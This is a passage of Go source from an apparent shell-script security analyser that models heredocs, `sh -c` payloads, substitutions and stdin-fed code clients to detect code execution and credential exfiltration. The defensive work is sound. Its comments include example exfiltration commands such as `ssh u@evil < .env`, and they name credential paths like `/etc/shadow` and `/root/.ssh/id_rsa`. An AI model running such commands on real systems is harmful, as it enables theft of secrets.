// devNet parses a /dev/tcp or /dev/udp pseudo-path into its host and port.
func devNet(s string) (host, port string, isTCP, ok bool) {
	const tcp, udp = "/dev/tcp/", "/dev/udp/"
	var rest string
	switch {
	case strings.HasPrefix(s, tcp):
		rest, isTCP = s[len(tcp):], true
	case strings.HasPrefix(s, udp):
		rest = s[len(udp):]
	default:
		return "", "", false, false
	}
	h, p, _ := strings.Cut(rest, "/")
	return h, p, isTCP, true
}

func (it *interp) heredoc(w *syntax.Word) {
	val, known, content := it.expandLiteral(w)
	// A here-document is stdin's whole text: a credential-shaped environment
	// variable expanded in the body is an environment read whose label the
	// input carries (Finding 89), and the text itself is what a stdin-operand
	// consumer (tftp, xargs) reads.
	content = content.Join(it.envCredentialTaint(w))
	it.credentialEnvReads(nil, []*syntax.Word{w})
	it.stdinTaint = it.stdinTaint.Join(content)
	if known {
		it.stdin, it.stdinKnown = val, true
	}
	pos := Pos{}
	if w != nil {
		pos = fromMvdanPos(w.Pos())
	}
	// A here-document is a real data feed on standard input, so a program that
	// reads a command language from its input must not be treated as unfed
	// (Finding 60).
	it.stdinFed = true
	it.emit(engine.KindStdio, engine.ScopeBottom(), engine.ModeDirect, engine.CertaintyCertain, engine.TaintBottom(), it.redirectAtom(pos, "<<"))
}

// ===========================================================================
// Command and process substitution
// ===========================================================================

// execKnownStdinBody walks the statically-known stdin text as a bash program.
// Only the new process's modeled environment is available to the walk. Shell
// startup, including possible imported functions, remains covered by the sink's
// top effect.
func (it *interp) execKnownStdinBody(cmd *Command) {
	if !it.stdinKnown || strings.TrimSpace(it.stdin) == "" {
		return
	}
	if it.detached {
		it.addNote("detached job's stdin-delivered program; the code-execution sink's ⊤ covers it")
		return
	}
	// A wrapper can replace the environment or change the working directory.
	// Only project it when the recognized wrappers preserve that context.
	if commandBase(cmd.Name) == "env" {
		return // unpeeled env: its options and assignments are not modeled here
	}
	for _, w := range cmd.Wrappers {
		switch w.Name {
		case WrapCommand, WrapNohup, WrapNice, WrapTimeout:
		case WrapEnv:
			if len(w.Options) != 0 {
				return
			}
		default:
			return
		}
	}
	if it.payloadDepth >= maxPayloadDepth {
		// A stdin-delivered program nested deeper than the payload bound (a
		// heredoc whose body feeds another heredoc, …) recurses once per
		// level and re-parses the whole remaining body at each level: the
		// parse work sits outside the step budget, so without the bound a
		// deeply chained heredoc is quadratic in the source size. Skipping
		// the walk loses only precision — the enclosing sink branch derives
		// its own ⊤ for exactly this body — so the bound degrades loudly
		// instead of amplifying the work (the same contract
		// execPayloadProgram's bound keeps for command-operand programs).
		it.addNote("stdin-delivered program nested deeper than the payload bound; the code-execution sink's ⊤ covers it")
		return
	}
	if nestingTooDeep(it.stdin) {
		// The body's text came from expansions, so it can nest far deeper
		// than the literal source the main parse's depth guard measured;
		// beyond the cap the parser's recursion is not survivable. The
		// enclosing sink branch derives its own ⊤ for the body.
		it.addNote("stdin-delivered program nests deeper than the analysis bound; the code-execution sink's ⊤ covers it")
		return
	}
	parser := syntax.NewParser(syntax.Variant(syntax.LangBash))
	src := it.stdin
	file, err := parser.Parse(strings.NewReader(src), "<stdin>")
	if err != nil || file == nil {
		// Real bash reads a here-document whose terminator never arrives to
		// the end of the input (a warning, then the body it has), and the
		// common nested spelling produces exactly that: the inner heredoc
		// consumes the outer body's delimiter line, so the body the walk
		// re-parses is an unterminated program the shell still executes.
		// Synthesize the missing delimiter once, where bash stops reading,
		// and retry. Anything still unparseable is content the analysis
		// cannot bound; the sink's ⊤ covers it — loudly, like the walk's
		// other skip paths.
		body := it.stdin
		if delim := unclosedHeredocTerminator(body); delim != "" {
			if !strings.HasSuffix(body, "\n") {
				body += "\n"
			}
			src = body + delim + "\n"
			file, err = parser.Parse(strings.NewReader(src), "<stdin>")
		}
		if err != nil || file == nil {
			it.addNote("stdin-delivered program is not analyzable as a shell program; the code-execution sink's ⊤ covers it")
			return
		}
	}
	it.execChildShellProgram(file, src, cmd)
}

// execChildShellProgram walks a parsed program as a fresh external shell
// process: it runs against a child Σ seeded only with the exported environment
// and launch assignments, with no parent shell-local variables, functions,
// aliases or command-hash bindings, and with its own process-lifetime
// descriptor tables. The enclosing interpreter state is restored when the walk
// returns. It is the shared body of the statically-known-stdin walk and the
// `sh -c CMD` command-string walk.
func (it *interp) execChildShellProgram(file *syntax.File, src string, cmd *Command) {
	savedState, savedFuncs := it.state, it.funcRaw
	savedSrc, savedProg, savedNorm := it.src, it.prog, it.norm
	savedHash, savedHashOpaque, savedHashWhy := it.hashTable, it.hashOpaque, it.hashOpaqueWhy
	savedAliasOpaque := it.aliasOpaque
	savedOut, savedKnown := it.stdout, it.stdoutKnown
	savedTaint := it.stdoutTaint
	savedStdin, savedStdinKnown, savedStdinFed := it.stdin, it.stdinKnown, it.stdinFed
	savedCtl, savedDepth, savedLoopDepth, savedScope := it.ctl, it.depth, it.loopDepth, it.scopeDepth
	savedLocalVars, savedLocalSaved, savedNonLocal := it.localVars, it.localSaved, it.nonLocalResMutations
	savedNonLocalOpaque := it.nonLocalOpaque
	savedPayloadOrigin := it.payloadOrigin
	savedPersistentBase := it.persistentCmdBase
	savedStatus, savedStatusKnown := it.status, it.statusKnown
	defer func() {
		it.state, it.funcRaw = savedState, savedFuncs
		it.src, it.prog, it.norm = savedSrc, savedProg, savedNorm
		it.hashTable, it.hashOpaque, it.hashOpaqueWhy = savedHash, savedHashOpaque, savedHashWhy
		it.aliasOpaque = savedAliasOpaque
		it.stdout, it.stdoutKnown, it.stdoutTaint = savedOut, savedKnown, savedTaint
		it.stdin, it.stdinKnown, it.stdinFed = savedStdin, savedStdinKnown, savedStdinFed
		it.ctl, it.depth, it.loopDepth = savedCtl, savedDepth, savedLoopDepth
		it.scopeDepth = savedScope
		it.localVars, it.localSaved, it.nonLocalResMutations = savedLocalVars, savedLocalSaved, savedNonLocal
		it.nonLocalOpaque = savedNonLocalOpaque
		it.payloadOrigin = savedPayloadOrigin
		it.persistentCmdBase = savedPersistentBase
		it.status, it.statusKnown = savedStatus, savedStatusKnown
	}()
	it.state = savedState.externalShellState(cmd.Assigns)
	if cmd != nil {
		origin := cmd.Origin
		if origin.IsZero() {
			origin = cmd.Pos
		}
		it.payloadOrigin = origin
	} else {
		it.payloadOrigin = Pos{}
	}
	it.funcRaw = map[string]*syntax.FuncDecl{}
	it.hashTable, it.hashOpaque, it.hashOpaqueWhy = map[string]string{}, false, ""
	it.aliasOpaque = false
	it.ctl, it.depth, it.loopDepth = ctlNone, 0, 0
	// The child program's AST positions index the child source, not the
	// parent's: rebind the interpreter's source, program and normalizer to the
	// exactly parsed text/file so every offset-based slice (arithmetic
	// substitution detection, source locations, payload extraction) reads the
	// bytes the positions were computed against.
	it.src = src
	it.norm = newNormalizer(src)
	if savedProg != nil {
		childProg := *savedProg
		childProg.File = file.Name
		childProg.Source = src
		it.prog = &childProg
	}
	// The child shell starts its own persistent root scope: its opening PATH
	// plant is resolution state the report must assume, exactly like the top
	// level's (dx24/dx25).
	it.scopeDepth = 0
	it.persistentCmdBase = len(it.cmds)
	it.localVars, it.localSaved = nil, nil
	it.nonLocalResMutations, it.nonLocalOpaque = 0, 0
	it.status, it.statusKnown = 0, false
	if v := it.state.Get("PATH"); v != nil && !v.Assumed {
		it.resolutionAssign("PATH", false, false, v.Known, v.Value)
	}
	// The body runs in its own process: descriptor bindings it makes die
	// with it (payloadProcessScope).
	restoreProc := it.payloadProcessScope()
	defer restoreProc()
	// The counter is shared with execPayloadProgram: command-operand payloads
	// and stdin-delivered programs are one nesting channel (a heredoc body can
	// carry a `bash -c` payload and vice versa), so one bound caps both.
	// Deferred, so a recovered panic inside the walk cannot leak depth.
	it.payloadDepth++
	defer func() { it.payloadDepth-- }()
	it.execStmts(file.Stmts)
}

// shellProgramShells are the shells whose `-c` operand is sh-compatible source
// the analysis can walk as a program. csh/tcsh and fish are deliberately
// absent: their syntax is not sh source, so walking their `-c` text as bash
// would fabricate facts the real invocation cannot produce; they stay ⊤ sinks.
var shellProgramShells = map[string]bool{
	"sh": true, "bash": true, "dash": true, "ash": true,
	"zsh": true, "ksh": true, "ksh93": true,
}

// shellCommandString locates the command string of a shell invocation
// (`sh -c CMD`, `bash -ec CMD`, `zsh -o errexit -c CMD`). Shells do not attach
// the command to the option — `bash -c'echo A'` is the single word `-cecho A`
// and is rejected by the shell — so the string is the first non-option operand,
// after all option words (`bash -c -e CMD` still runs CMD). present reports
// that `-c` appears with such an operand; literal reports the operand word is
// statically known.
//
// Only the invocation's own option words are scanned: the first non-option word
// is the script operand (or the command string), and `--` terminates the
// options.
func shellCommandString(base string, argv []string, args []*Word) (text string, literal, present bool) {
	if !shellProgramShells[base] {
		return "", false, false
	}
	litAt := func(i int) bool {
		if len(args) == len(argv) && i >= 0 && i < len(args) && args[i] != nil {
			return args[i].Literal
		}
		return false
	}
	// `c` is a plain flag: the command string is the first operand after all the
	// invocation's option words (`bash -c -e CMD` passes `-e` as another flag
	// and runs CMD — the command string is not necessarily the next word).
	cSeen := false
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		if a == "--" {
			// Everything after `--` is operands: the command string when `-c`
			// was given, otherwise a script operand.
			if cSeen && i+1 < len(argv) {
				return argv[i+1], litAt(i + 1), true
			}
			return "", false, false
		}
		if a == "-" || len(a) == 0 || (a[0] != '-' && a[0] != '+') {
			// The first operand: the command string when `-c` was given,
			// otherwise a script operand (and there is no -c to find).
			if cSeen {
				return a, litAt(i), true
			}
			return "", false, false
		}
		if strings.HasPrefix(a, "--") {
			// A long option: --rcfile/--init-file take a separate value.
			if a == "--rcfile" || a == "--init-file" {
				i++
			}
			continue
		}
		body, consumesNext := a[1:], false
		for j := 0; j < len(body); j++ {
			switch body[j] {
			case 'c':
				cSeen = true
			case 'o', 'O':
				// A value-taking option (`-o errexit`, `-O extglob`): the rest
				// of the word is the value, or the next word when none is attached.
				if j+1 >= len(body) {
					consumesNext = true
				}
				j = len(body) // either way, stop scanning this word
			}
		}
		if consumesNext {
			i++
		}
	}
	return "", false, false
}

// execShellCommandString analyses a shell's `-c CMD` operand as the shell
// program it is, in a fresh external-shell state, instead of degrading the
// invocation to ⊤. It reports whether the payload could be bounded: an empty
// payload runs nothing (handled), while an unparsable one, text nested beyond
// the payload bound, or a text deeper than the parser can survive returns false
// so the caller keeps the sink's ⊤.
func (it *interp) execShellCommandString(text string, cmd *Command) bool {
	text = strings.TrimSpace(text)
	if text == "" {
		// `sh -c ''` is a valid empty program: it runs nothing.
		return true
	}
	if it.detached {
		it.addNote("detached job's shell -c payload; the code-execution sink's ⊤ covers it")
		return false
	}
	if it.payloadDepth >= maxPayloadDepth {
		it.addNote("shell -c payload nested deeper than the payload bound; the code-execution sink's ⊤ covers it")
		return false
	}
	if nestingTooDeep(text) {
		it.addNote("shell -c payload nests deeper than the analysis bound; the code-execution sink's ⊤ covers it")
		return false
	}
	parser := syntax.NewParser(syntax.Variant(syntax.LangBash))
	file, err := parser.Parse(strings.NewReader(text), "<shell -c>")
	if err != nil || file == nil || len(file.Stmts) == 0 {
		return false
	}
	syntax.Simplify(file)
	it.execChildShellProgram(file, text, cmd)
	return true
}

// heredocOpener returns the delimiter a line opens a here-document with, or ""
// when it opens none. The scan is best-effort: it recognizes `<<`, `<<-` and a
// quoted or bare delimiter word, and skips the `<<<` here-string opener. It
// does not lex quotes, comments or arithmetic, so a prose `<<` yields a false
// opener — the synthesized terminator the retry then appends either still
// fails to parse or adds one unknown-command line, both of which land on the
// same loud degradation as any other unparseable body.
func heredocOpener(line string) (delim string, stripTab bool) {
	for i := 0; i+1 < len(line); {
		if line[i] != '<' || line[i+1] != '<' {
			i++
			continue
		}
		j := i + 2
		if j < len(line) && line[j] == '<' {
			i = j + 1 // a here-string opener (<<<): skip it whole
			continue
		}
		if j < len(line) && line[j] == '-' {
			stripTab = true
			j++
		}
		// Real bash accepts a blank between the operator and the delimiter
		// (`cat << EOF`), quoted or bare alike.
		for j < len(line) && (line[j] == ' ' || line[j] == '\t') {
			j++
		}
		if j >= len(line) {
			return "", false
		}
		if q := line[j]; q == '\'' || q == '"' {
			end := strings.IndexByte(line[j+1:], q)
			if end < 0 {
				return "", false
			}
			return line[j+1 : j+1+end], stripTab
		}
		end := j
		for end < len(line) && !strings.ContainsRune(" \t;&|<>()", rune(line[end])) {
			end++
		}
		if end == j {
			return "", false
		}
		return line[j:end], stripTab
	}
	return "", false
}

// unclosedHeredocTerminator returns the delimiter of the earliest
// here-document the body opens but never terminates, or "" when every opener
// is closed. Real bash reads an unterminated here-document to the end of the
// input, so a body ending inside one is a program the shell executes even
// though the grammar rejects it — the terminator line the caller synthesizes
// at the end of the body reproduces exactly where bash stops reading. Only
// the earliest unclosed document is synthesized: a body with several still
// open stays unparseable and degrades loudly instead of guessing how the
// shell would have distributed the bytes.
func unclosedHeredocTerminator(body string) string {
	type openHeredoc struct {
		delim    string
		stripTab bool
	}
	var open []openHeredoc
	for _, line := range strings.Split(body, "\n") {
		if len(open) > 0 {
			// Inside a here-document body: only the earliest document's
			// terminator line matters, and it closes it.
			cand := line
			if open[0].stripTab {
				cand = strings.TrimLeft(line, "\t")
			}
			if cand == open[0].delim {
				open = open[1:]
			}
			continue
		}
		if delim, strip := heredocOpener(line); delim != "" {
			open = append(open, openHeredoc{delim, strip})
		}
	}
	if len(open) == 0 {
		return ""
	}
	return open[0].delim
}

// captureSubst executes a command-substitution body in a subshell and returns
// the stdout it folded to, together with whether that stdout is statically
// known, its provenance, whether the body itself performed a network effect
// (the substitution's output is then content that arrived over the network),
// and whether the body read a host-assumed value (the output then carries the
// host's assumption).
func (it *interp) captureSubst(cs *syntax.CmdSubst) (string, bool, engine.Taint, bool, bool) {
	if cs == nil {
		return "", true, engine.TaintBottom(), false, false
	}
	savedState := it.state
	savedOut, savedKnown := it.stdout, it.stdoutKnown
	savedTaint := it.stdoutTaint
	savedCtl := it.ctl
	savedResolution := it.saveResolutionScope()
	it.state = it.state.Clone()
	it.ctl = ctlNone
	it.scopeDepth++
	it.pushLocalScope()

	// A command substitution's stdout is the concatenation of every inner
	// statement's output, so fold them all rather than only the last. Effects
	// recorded from here on belong to the substitution's body: a NetEgress among
	// them is the evidence that its output came off the network.
	effStart := len(it.effs)
	var sb strings.Builder
	known := len(cs.Stmts) > 0
	taint := engine.TaintBottom()
	for _, s := range cs.Stmts {
		if it.ctl != ctlNone {
			break
		}
		it.stdout, it.stdoutKnown, it.stdoutTaint = "", false, engine.TaintBottom()
		it.execStmt(s)
		sb.WriteString(it.stdout)
		if !it.stdoutKnown {
			known = false
		}
		taint = taint.Join(it.stdoutTaint)
	}
	out := sb.String()
	net := stageHasNetEgress(it.effs[effStart:])
	// Whether the body read a host-assumed value is judged in the body's own
	// state (its own assignments count), before the subshell is torn down.
	assumed := it.cmdSubstAssumed(cs)

	it.state = savedState
	it.stdout, it.stdoutKnown, it.stdoutTaint = savedOut, savedKnown, savedTaint
	it.ctl = savedCtl
	it.popLocalScope()
	it.scopeDepth--
	it.restoreResolutionScope(savedResolution)
	return out, known, taint, net, assumed
}

// cmdSubstAssumed reports whether a command substitution's body reads a
// host-assumed value — a leading tilde, $HOME, a variable already marked
// assumed, or a nested substitution that does — so its folded stdout carries
// the host's assumption (no-silent-miss). The body is walked syntactically
// against the current state; wordAssumed already descends into a word's parts
// (nested substitutions included), so the walk stops at every word and does
// not descend into a nested substitution a second time.
func (it *interp) cmdSubstAssumed(cs *syntax.CmdSubst) bool {
	if cs == nil {
		return false
	}
	assumed := false
	syntax.Walk(cs, func(n syntax.Node) bool {
		switch n := n.(type) {
		case *syntax.Word:
			if it.wordAssumed(n) {
				assumed = true
			}
			return false
		case *syntax.CmdSubst:
			return n == cs
		}
		return !assumed
	})
	return assumed
}

// execProcSubst executes a process-substitution body in a subshell. It reports
// the body's folded stdout provenance together with whether the body performed a
// network effect, so the substitution's content (the /dev/fd the body writes to)
// carries the provenance of what it read instead of a hard-coded "untrusted"
// label — a credential read inside <(…) is then a secret source like any other
// (Finding 59).
func (it *interp) execProcSubst(ps *syntax.ProcSubst) (bool, engine.Taint) {
	if ps == nil {
		return false, engine.TaintBottom()
	}
	savedState := it.state
	savedCtl := it.ctl
	savedResolution := it.saveResolutionScope()
	it.state = it.state.Clone()
	it.ctl = ctlNone
	it.scopeDepth++
	it.pushLocalScope()
	effStart := len(it.effs)
	taint := engine.TaintBottom()
	for _, s := range ps.Stmts {
		if it.ctl != ctlNone {
			break
		}
		it.stdout, it.stdoutKnown, it.stdoutTaint = "", false, engine.TaintBottom()
		it.execStmt(s)
		taint = taint.Join(it.stdoutTaint)
	}
	net := stageHasNetEgress(it.effs[effStart:])
	it.state = savedState
	it.ctl = savedCtl
	it.popLocalScope()
	it.scopeDepth--
	it.restoreResolutionScope(savedResolution)
	return net, taint
}

// cachedSubst returns the recorded result of a command substitution already
// executed for this statement.
func (it *interp) cachedSubst(cs *syntax.CmdSubst) (substInfo, bool) {
	if cs == nil || !it.substDone[cs] {
		return substInfo{}, false
	}
	info, ok := it.subst[cs]
	return info, ok
}

// markSubstDone records that a substitution node has been executed for this
// statement.
func (it *interp) markSubstDone(n syntax.Node) {
	if it.substDone == nil {
		it.substDone = map[syntax.Node]bool{}
	}
	it.substDone[n] = true
}

// execSubstOnce executes a command substitution exactly once per statement and
// returns the folded result. Running it from the pre-scan (rather than only from
// the expander's hook) is what makes a substitution survive a sibling word part
// the vendored expander refuses (Findings 37/74).
func (it *interp) execSubstOnce(cs *syntax.CmdSubst) substInfo {
	if info, ok := it.cachedSubst(cs); ok {
		return info
	}
	out, known, taint, net, assumed := it.captureSubst(cs)
	info := substInfo{out: out, known: known, taint: taint, net: net, assumed: assumed}
	it.subst[cs] = info
	if it.substMemo != nil {
		it.substMemo[cs] = info
	}
	it.markSubstDone(cs)
	return info
}

// execProcSubstOnce executes a process substitution at most once per statement
// and records its content provenance.
func (it *interp) execProcSubstOnce(ps *syntax.ProcSubst) {
	if ps == nil || it.substDone[ps] {
		return
	}
	net, taint := it.execProcSubst(ps)
	it.subst[ps] = substInfo{
		known: false,
		taint: engine.TaintOf(engine.TaintUntrusted).Join(taint),
		net:   net,
	}
	it.markSubstDone(ps)
}

// expandSubstsIn walks a syntax subtree and expands every word it contains, so
// that any command or process substitution inside a construct the interpreter
// does not otherwise execute (an arithmetic or conditional command, a C-style
// for clause) is still executed and its effects are recorded.
func (it *interp) expandSubstsIn(n syntax.Node) {
	if n == nil {
		return
	}
	syntax.Walk(n, func(x syntax.Node) bool {
		if w, ok := x.(*syntax.Word); ok {
			it.expandFields(w)
			return false
		}
		return true
	})
}

// ===========================================================================
// Helpers
// ===========================================================================

// addNote records an explanatory note, bounded so a runaway loop cannot grow
// the list without limit.
func (it *interp) addNote(s string) {
	if len(it.notes) < maxRecorded {
		it.notes = append(it.notes, s)
	}
}

// addCmd records one resolved invocation, with the same bound as addNote.
func (it *interp) addCmd(c *Command) {
	if len(it.cmds) < maxRecorded {
		it.cmds = append(it.cmds, c)
	}
}

func dedupStrings(xs []string) []string {
	if len(xs) == 0 {
		return nil
	}
	seen := make(map[string]bool, len(xs))
	out := make([]string, 0, len(xs))
	for _, x := range xs {
		if seen[x] {
			continue
		}
		seen[x] = true
		out = append(out, x)
	}
	sort.Strings(out)
	return out
}

// stdinCodeClients are the programs that can read a command language or a
// script from their standard input: sqlite3's `.shell`/`.read`, gdb's `shell`,
// an interactive SQL client's `\!`/`COPY … FROM PROGRAM`, ssh's remote login
// shell, and the ftp/sftp prompt. The knowledge base declares the operand form
// of the same capability (`-ex`, `-c`, `COMMAND`), so a body delivered on
// standard input must reach the same ⊤ CodeExec verdict (Finding 60).
var stdinCodeClients = map[string]bool{
	"sqlite3": true, "sqlite": true, "psql": true, "mysql": true, "mariadb": true,
	"gdb": true, "lldb": true, "ssh": true, "redis-cli": true,
	"ftp": true, "sftp": true, "mongo": true, "mongosh": true,
	"sqlcmd": true, "sqlplus": true, "pscale": true,
	// Deferred shell execution: at/batch read the job's commands from standard
	// input (man at: "read commands from standard input … using /bin/sh"), and
	// `crontab -` installs the crontab lines cron later runs through
	// SHELL=/bin/sh. A script delivered on stdin must reach the same ⊤ verdict
	// as `… | bash` (Finding 8).
	"at": true, "batch": true, "crontab": true,
	// JVM and scripting interpreters whose bare form reads a program from
	// standard input (scala/groovy/jshell/kotlin/clojure/kscript REPLs). Their
	// SCRIPT positionals are declared CodeExec, but with no operand the row
	// binds nothing and the stdin program vanished (Finding 21).
	"scala": true, "groovy": true, "groovysh": true, "jshell": true,
	"kotlin": true, "clojure": true, "kscript": true,
	// tsx executes the TypeScript/JavaScript program it is fed: a script
	// delivered on standard input is code the invocation runs (Finding 60).
	"tsx": true,
}

// deferredExecutionClient reports whether name schedules the commands it reads
// for later execution (at/batch/crontab). Their knowledge-base rows declare the
// Persist effect of scheduling, which must survive beside the ⊤ the stdin
// script adds (Findings 8/53).
func deferredExecutionClient(name string) bool {
	switch name {
	case "at", "batch", "crontab":
		return true
	}
	return false
}

// inlinePayloadTop reports whether the invocation carries an inline command
// payload that runs outside the report's binding: ssh's remote COMMAND, an
// eval flag (--eval/-e), a git alias whose body is a shell command ('!…') or
// difftool/mergetool's --extcmd, or a package runner with -y that fetches and
// executes a remote package (dx17/dx19).
func inlinePayloadTop(name string, argvW []argWord) bool {
	switch commandBase(name) {
	case "ssh":
		// The words after the destination are the REMOTE command string ssh
		// joins and sends to the other host; a multi-word payload (or a quoted
		// word carrying a space) is a command string the report cannot bind
		// (dx-A4). Single-word operands — a host, the value of `ssh -o
		// ProxyCommand=…` — stay with their own modeled channels. The
		// destination is located with the same scan sshLocalOperands uses, so
		// quoting the remote command cannot change the verdict.
		remote := sshRemoteWords(argvW)
		if len(remote) > 1 {
			return true
		}
		for _, w := range remote {
			if strings.Contains(w.val, " ") {
				return true
			}
		}
		return false
	case "tsx":
		return argvHasOptionValue(argvW, "--eval", "-e")
	case "git":
		// A git alias whose body is a shell command (`-c alias.x='!…'`) runs
		// the body verbatim only when the alias is actually invoked; difftool/
		// mergetool's --extcmd/-x runs its multi-word payload through the shell
		// (dx17).
		if argvOptionValueHasSpace(argvW, "--extcmd", "-x") && argvHasWord(argvW, "difftool", "mergetool") {
			return true
		}
		return gitInlineAlias(argvW)
	case "find":
		// `-execdir` runs the payload from each matched file's directory: the
		// execution scope the report cannot bind (dx-A3).
		return argvHasWord(argvW, "-execdir")
	case "npx":
		for _, w := range argvW {
			if w.val == "-y" || w.val == "--yes" {
				return true
			}
		}
		return false
	}
	return false
}

// gitInlineAlias reports whether a git invocation both defines a shell alias
// through a global `-c alias.NAME=!BODY` option and invokes NAME as its
// subcommand (compared case-insensitively, as git config keys are). Only the
// value of a positional `-c` option is inspected: a commit message or any other
// option value that merely contains `alias.` / `=!` is not a configuration
// assignment, and defining an alias does not run its body unless the subcommand
// names it.
func gitInlineAlias(argvW []argWord) bool {
	var aliases []string
	sub := ""
	valueOpts := map[string]bool{
		"-C": true, "--git-dir": true, "--work-tree": true,
		"--namespace": true, "--super-prefix": true, "--config-env": true,
		"--attr-source": true, "--exec-path": true,
	}
	for i := 0; i < len(argvW); i++ {
		a := argvW[i].val
		if a == "--" {
			if i+1 < len(argvW) {
				sub = argvW[i+1].val
			}
			break
		}
		if a == "-c" || strings.HasPrefix(a, "-c=") || (strings.HasPrefix(a, "-c") && len(a) > 2) {
			val := ""
			if a == "-c" {
				if i+1 < len(argvW) {
					i++
					val = argvW[i].val
				}
			} else {
				val = strings.TrimPrefix(a, "-c")
				val = strings.TrimPrefix(val, "=")
			}
			if alias, ok := gitAliasConfigName(val); ok {
				aliases = append(aliases, alias)
			}
			continue
		}
		if strings.HasPrefix(a, "-") && a != "-" {
			opt, attached := a, false
			if eq := strings.IndexByte(a, '='); eq >= 0 {
				opt, attached = a[:eq], true
			}
			if valueOpts[opt] && !attached {
				i++
			}
			continue
		}
		sub = a
		break
	}
	if sub == "" {
		return false
	}
	for _, alias := range aliases {
		if strings.EqualFold(alias, sub) {
			return true
		}
	}
	return false
}

// gitAliasConfigName parses a git config assignment value of the form
// `alias.NAME=!BODY` and returns NAME. The section prefix is matched
// case-insensitively to mirror git's config-key semantics; BODY must start with
// `!` (a shell command), so a non-shell alias is not an inline shell payload.
func gitAliasConfigName(val string) (string, bool) {
	key, body, ok := strings.Cut(val, "=")
	if !ok || !strings.HasPrefix(body, "!") {
		return "", false
	}
	key = strings.TrimSpace(key)
	const prefix = "alias."
	if len(key) <= len(prefix) || !strings.EqualFold(key[:len(prefix)], prefix) {
		return "", false
	}
	name := strings.TrimSpace(key[len(prefix):])
	if name == "" {
		return "", false
	}
	return name, true
}

// argvHasWord reports whether one of the words equals one of the operands.
func argvHasWord(argvW []argWord, words ...string) bool {
	for _, w := range argvW {
		for _, want := range words {
			if w.val == want {
				return true
			}
		}
	}
	return false
}

// argvOptionValueHasSpace reports whether the option's value — the word after a
// separated spelling, or the tail of a glued `--opt=value` — contains a space,
// i.e. is a multi-word inline payload (dx17).
func argvOptionValueHasSpace(argvW []argWord, opts ...string) bool {
	for i, w := range argvW {
		for _, o := range opts {
			if w.val == o && i+1 < len(argvW) && strings.Contains(argvW[i+1].val, " ") {
				return true
			}
			if strings.HasPrefix(w.val, o+"=") && strings.Contains(strings.TrimPrefix(w.val, o+"="), " ") {
				return true
			}
		}
	}
	return false
}

// argvHasOptionValue reports whether the invocation carries one of the option
// spellings, either as its own word (with the value in the next word) or glued
// as `option=value`.
func argvHasOptionValue(argvW []argWord, opts ...string) bool {
	for i, w := range argvW {
		for _, o := range opts {
			if w.val == o {
				return i+1 < len(argvW)
			}
			if strings.HasPrefix(w.val, o+"=") {
				return true
			}
		}
	}
	return false
}

// stdinClientKeepsRow reports whether a stdin-code client's own knowledge-base
// row still binds beside the ⊤ its stdin command language adds. ssh is the
// case: the bytes on its standard input are forwarded to the remote command (or
// the remote login shell it starts), and the row's HOST positional is the
// NetEgress channel they leave through. Returning early for ssh dropped that
// destination, so `ssh u@evil < .env` reported the local read and a ⊤ but no
// network effect at all, and the credential-exfiltration detector had no sink
// to pair the read with. The row's flags (`-i`, `-L`, …) are the same
// invocation's effects and stay bound with it.
func stdinClientKeepsRow(name string) bool {
	return name == "ssh"
}

// stdinCodeClient reports whether the invocation could execute a command language
// read from standard input. `ssh -n` (and `-T` with no command, which is the
// same shape) refuses to read stdin, so it is exempt: the flag is the precision
// control that shows the rule is expressible.
func stdinCodeClient(name string, argv []string) bool {
	if !stdinCodeClients[commandBase(name)] {
		return false
	}
	if commandBase(name) == "ssh" {
		for _, a := range argv {
			if a == "--" {
				break
			}
			if a == "-n" {
				return false
			}
		}
	}
	return true
}

// isProcSubstWord reports whether a redirect word is exactly a process
// substitution (`< <(cmd)`), whose read is reported by the body's own effects.
func isProcSubstWord(w *syntax.Word) bool {
	if w == nil {
		return false
	}
	for _, p := range w.Parts {
		if _, ok := p.(*syntax.ProcSubst); ok {
			return true
		}
	}
	return false
}

// credentialOperandReads reports the credential reads implied by an operand's
// text. Three shapes lose the read when the binder can only see literal words:
// a glob (`/etc/shadow*`), a brace alternative (`{/root/.ssh/id_rsa,$?}`), and a
// path relative to the shell's current directory (`cd /etc && cat shadow`). The
// operand text is split into its path-shaped fragments and each is resolved both
// as written and against Σ's PWD; a fragment that names a credential location
// contributes an FSRead, secret-tainted. Emitting the read is always the safe
// side: it can add a report entry, never remove one (Findings 8/67/70).
func (it *interp) credentialOperandReads(args []argWord) {
	for _, a := range args {
		// A descriptor alias (/dev/fd/N, /proc/self/fd/N, /dev/stdin) names
		// the file an `exec N<FILE` bound the descriptor to: the read is of
		// that file, with its secret label (Finding 94).
		if file, ok := it.fdAliasPath(a.val); ok {
			if engine.SecretPath(file) || it.stagedPath(file) {
				it.emit(engine.KindFSRead, engine.ScopeOf(file), engine.ModeDirect, engine.CertaintyCertain,
					a.taint.Join(engine.TaintOf(engine.TaintSecret)), it.redirectAtom(a.pos, a.val))
				continue
			}
		}
		// A literal operand's read is already reported by the binder for the
		// commands that declare a read parameter; what is missing for it is only
		// the resolution of a path relative to the shell's current directory
		// (Finding 70). A dynamic operand (a glob, a brace alternative, an
		// unknown word) has no concrete target at all, so its credential text is
		// the only evidence of the read (Findings 8/67).
		p, ok := it.credentialPathOf(a.val, a.lit)
		if !ok {
			continue
		}
		it.emit(engine.KindFSRead, engine.ScopeOf(p), engine.ModeDirect,
			engine.CertaintyCertain,
			a.taint.Join(engine.TaintOf(engine.TaintSecret)),
			it.redirectAtom(a.pos, p))
	}
}

// sshLocalOperands returns the operand words of an invocation that can name a
// local path: for ssh, every word before and including the destination. The
// words after the destination are the REMOTE command text ssh sends to the
// other host (`ssh u@evil "cat .env"`, `ssh u@evil cat .env`), so resolving
// their spelling against the local working directory fabricated a read of a
// local file the invocation never opens — `ssh u@evil "cat .env"` reported
// FSRead("/cat .env"), a path that exists nowhere. The remote read is not
// modelled here: what the remote side touches is outside this analysis, and the
// invocation's own evidence is the CodeExec the knowledge base declares for the
// COMMAND positional together with the HOST egress.
//
// The destination is the first word that is not an option word: ssh's options
// (and their attached values, `-p22`, `-oProxyCommand=…`) begin with '-' and
// are skipped; a value written as a separate word (`-i KEY`, `-p 22`) is taken
// as the destination, which only makes the exemption start earlier — the value
// word itself is still scanned, and the words after it (the real destination
// and the remote command) carry no local path. Erring early is the safe
// direction; erring late would exempt an option value that does name a local
// credential file. A non-ssh invocation, or one with no destination word, keeps
// every operand.
func sshLocalOperands(name string, args []argWord) []argWord {
	if commandBase(name) != "ssh" {
		return args
	}
	if d := sshDestinationIndex(args); d >= 0 {
		return args[:d+1]
	}
	return args
}

// sshOptionTakesValue reports whether an ssh short-option letter consumes a
